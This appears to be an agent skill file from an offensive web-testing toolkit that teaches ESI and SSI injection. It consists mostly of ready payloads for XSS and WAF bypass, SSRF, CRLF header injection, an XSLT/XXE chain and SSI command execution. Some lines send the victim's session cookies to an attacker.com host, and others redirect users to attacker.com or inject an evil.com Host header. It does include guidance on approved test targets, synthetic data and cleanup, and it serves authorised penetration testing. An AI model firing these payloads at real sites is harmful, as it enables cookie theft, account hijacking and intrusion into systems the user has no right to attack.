---
name: esi-injection
description: Inject ESI/SSI tags to achieve XSS, cookie theft, SSRF, or WAF bypass via edge/cache layer processing. Use when target has CDN/cache layer (Varnish, Squid, Akamai, Fastly) or serves .shtml files.
---

# ESI & SSI Injection

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

ESI is processed by an edge/cache or other configured response processor; SSI is commonly processed by a web server. If user input reaches a response before that processing, directives can change the response after application validation. Determine the actual processing order and enabled directives.

Use an approved test page and a controlled callback endpoint with a unique marker. Restrict internal requests to designated test services, use synthetic cookies and files for disclosure checks, and remove stored directives and cached test responses afterward.

## Detection

**ESI indicators:**
- Response header: `Surrogate-Control: content="ESI/1.0"`
- CDN/cache layer present (Varnish, Squid, Akamai ETS, Fastly, NodeJS esi)

**SSI indicators:**
- File extensions: `.shtml`, `.shtm`, `.stm`
- `<!--#` directives in page source

**Blind detection:**
```html
hell<!--esi-->o
```
If the raw response becomes `hello`, comment processing may be occurring. A browser hides ordinary HTML comments too, so visual output alone is not an ESI fingerprint. Compare an ordinary comment control and an ESI include marker.

**OOB detection:**
```html
<esi:include src="https://callback.example/esi-UNIQUE-MARKER"/>
```
An attributable server-side callback confirms an outbound include fetch; it does not by itself establish access to a prohibited destination.

## ESI Capability Checks

Treat product names as leads; deployed versions and configuration decide behavior. Record support for includes, variables, request-cookie access, request-header modification, XSLT processing, host allowlists, and redirects. Test one capability at a time and compare a disabled or escaped-directive control. Historical Squid/Akamai research includes variable and header features that may be absent from Varnish/Fastly deployments.

## XSS via ESI

```html
<esi:include src=http://attacker.com/xss.html>
```

**WAF bypass** — ESI comments break up blocked keywords:
```html
<scr<!--esi-->ipt>aler<!--esi-->t(1)</sc<!--esi-->ript>
<img+src=x+on<!--esi-->error=ale<!--esi-->rt(1)>
```

**Variable-based bypass (Akamai/Squid):**
```html
x=<esi:assign name="v" value="'cript'"/><s<esi:vars name="$(v)"/>>alert(1)</s<esi:vars name="$(v)"/>>
```

## Cookie Theft

**Exfil via include (Squid/Akamai):**
```html
<esi:include src=http://attacker.com/$(HTTP_COOKIE)>
<esi:include src="http://attacker.com/?c=$(HTTP_COOKIE{'JSESSIONID'})"/>
```

**HttpOnly reflection (render cookie in page):**
```html
<!--esi $(HTTP_COOKIE) -->
```

**HttpOnly + XSS combo:**
```html
<!--esi/$url_decode('"><svg/onload=prompt(document.domain)>')/-->
```

## SSRF

```html
<esi:include src="http://approved-internal.example:8080/esi-marker"/>
```

## Header Injection / Open Redirect

```html
<!--esi $add_header('Location','http://attacker.com') -->
```

**CRLF via ESI (CVE-2019-2438):**
```html
<esi:include src="http://example.com/x">
<esi:request_header name="User-Agent" value="12345
Host: evil.com"/>
</esi:include>
```

## ESI + XSLT = XXE Chain

If ESI supports `dca="xslt"`:
```html
<esi:include src="http://attacker.com/data.xml" dca="xslt" stylesheet="http://attacker.com/evil.xsl"/>
```
Confirm whether the XSLT processor resolves external entities or resources using a controlled marker. Acceptance of `dca="xslt"` alone does not prove XXE.

## SSI Payloads

**Info disclosure:**
```html
<!--#echo var="DOCUMENT_NAME" -->
<!--#printenv -->
```

**File inclusion:**
```html
<!--#include virtual="/test-fixtures/ssi-marker.txt" -->
```
`virtual` names a URL path, not an arbitrary filesystem path. Test filesystem-relative inclusion separately only where the server's supported SSI syntax and scope permit it.

**RCE:**
```html
<!--#exec cmd="printf SSI_EXEC_MARKER" -->
```
This is a directive payload for the target's SSI processor. Success is the marker produced by that processor, with an escaped-directive control showing it was not merely reflected.

## Chain With
- xslt-injection (ESI+XSLT→XXE escalation)
- blind-ssrf-chains (ESI include to internal services)
- csp-bypass (evaluate whether the final response CSP permits any injected executable content)
- web-cache-deception-path (poison cached ESI responses)

## Reference
- https://gosecure.ai/blog/2018/04/03/beyond-xss-edge-side-include-injection/ (GoSecure, ESI injection research)
- https://gosecure.ai/blog/2019/05/02/esi-injection-part-2-abusing-specific-implementations/ (Implementation-specific abuse)
